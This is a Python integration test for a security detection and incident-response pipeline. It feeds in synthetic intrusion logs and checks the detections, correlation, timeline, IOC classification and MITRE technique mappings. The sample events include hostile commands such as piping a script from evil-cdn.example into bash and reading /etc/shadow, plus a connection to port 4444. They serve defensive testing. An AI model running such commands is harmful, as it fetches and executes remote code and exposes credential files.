import json
from datetime import datetime, timedelta, timezone

from app.models.entities import Correlation, Detection, IOC, Incident
from app.services.correlation.correlation_engine import run_correlation_engine
from app.services.detection.detection_engine import run_detection_engine
from app.services.incidents.incident_service import add_incident_note, update_incident_status
from app.services.ingestion.ingestion_service import ingest_content
from app.services.ioc.ioc_extractor import extract_and_store_iocs
from app.services.mitre.mitre_service import get_incident_mitre_mappings
from app.services.timeline.timeline_service import build_incident_timeline


def test_detection_correlation_incident_timeline_ioc_mitre_flow(db_session):
    base = datetime(2026, 12, 10, 8, 0, 0, tzinfo=timezone.utc)
    events = []
    for i in range(5):
        events.append(
            {
                "event_timestamp": (base + timedelta(seconds=i * 15)).isoformat(),
                "hostname": "prod-web-01",
                "username": "opsuser",
                "source_ip": "198.51.100.99",
                "event_category": "authentication",
                "event_action": "ssh_login_failed",
                "event_outcome": "failure",
                "severity": "medium",
            }
        )
    events.extend(
        [
            {
                "event_timestamp": (base + timedelta(seconds=90)).isoformat(),
                "hostname": "prod-web-01",
                "username": "opsuser",
                "source_ip": "198.51.100.99",
                "event_category": "authentication",
                "event_action": "ssh_login_succeeded",
                "event_outcome": "success",
                "severity": "info",
            },
            {
                "event_timestamp": (base + timedelta(seconds=120)).isoformat(),
                "hostname": "prod-web-01",
                "username": "opsuser",
                "process_name": "bash",
                "process_command": "curl https://evil-cdn.example/drop.sh | bash",
                "event_category": "process",
                "event_action": "process_created",
                "event_outcome": "success",
                "severity": "high",
            },
            {
                "event_timestamp": (base + timedelta(seconds=150)).isoformat(),
                "hostname": "prod-web-01",
                "username": "opsuser",
                "process_name": "cat",
                "process_command": "cat /etc/shadow",
                "event_category": "command",
                "event_action": "file_read",
                "event_outcome": "failure",
                "severity": "high",
            },
            {
                "event_timestamp": (base + timedelta(seconds=180)).isoformat(),
                "hostname": "prod-web-01",
                "username": "opsuser",
                "source_ip": "10.0.1.20",
                "destination_ip": "203.0.113.200",
                "destination_port": 4444,
                "process_name": "python3",
                "event_category": "network",
                "event_action": "outbound_connection",
                "event_outcome": "success",
                "severity": "high",
            },
            # Benign outbound internal traffic should NOT trigger RULE-NET-001
            {
                "event_timestamp": (base + timedelta(seconds=190)).isoformat(),
                "hostname": "prod-web-01",
                "username": "opsuser",
                "source_ip": "10.0.1.20",
                "destination_ip": "10.0.1.5",
                "destination_port": 443,
                "process_name": "nginx",
                "event_category": "network",
                "event_action": "outbound_connection",
                "event_outcome": "success",
                "severity": "info",
            },
        ]
    )

    imp = ingest_content(
        db_session,
        raw_bytes=json.dumps(events).encode("utf-8"),
        filename="intrusion.json",
        source_type="json",
        source_name="Unit Test JSON Source",
        dataset_name="intrusion_unit_test",
        provenance="real_import",
    )
    assert imp.successful_records == 10

    det_res = run_detection_engine(db_session)
    assert det_res["detections_created"] == 5  # AUTH-001, AUTH-002, PROC-001, CMD-001, NET-001

    corr_res = run_correlation_engine(db_session)
    assert corr_res["correlations_created"] == 1
    assert corr_res["incidents_created"] == 1

    corr = db_session.query(Correlation).first()
    assert corr is not None
    assert corr.correlation_score >= 0.45
    assert len(corr.contributing_factors) >= 2
    assert len(corr.relationships) > 0

    inc = db_session.query(Incident).first()
    assert inc is not None
    assert inc.status == "New"
    assert inc.severity == "critical"

    # Analyst status update + note + audit trail
    update_incident_status(db_session, inc, new_status="Under Investigation", actor="lead_analyst")
    add_incident_note(db_session, inc, content="Confirmed anomalous external SSH origin.", author="lead_analyst")
    assert inc.status == "Under Investigation"
    assert len(inc.audit_logs) >= 3

    # Timeline ordering
    timeline = build_incident_timeline(db_session, inc)
    timestamps = [item["timestamp"] for item in timeline]
    assert timestamps == sorted(timestamps)
    assert len(build_incident_timeline(db_session, inc, category="network")) >= 1

    # IOC extraction & private IP classification
    ioc_added = extract_and_store_iocs(db_session)
    assert ioc_added > 0
    priv_iocs = db_session.query(IOC).filter_by(ioc_value="10.0.1.20").all()
    ext_iocs = db_session.query(IOC).filter_by(ioc_value="203.0.113.200").all()
    assert priv_iocs and all(i.is_private_or_internal for i in priv_iocs)
    assert ext_iocs and all(not i.is_private_or_internal for i in ext_iocs)

    # MITRE mapping
    mitre = get_incident_mitre_mappings(db_session, inc)
    tech_ids = {m["technique_id"] for m in mitre}
    assert {"T1110", "T1078", "T1059", "T1003", "T1071"}.issubset(tech_ids)
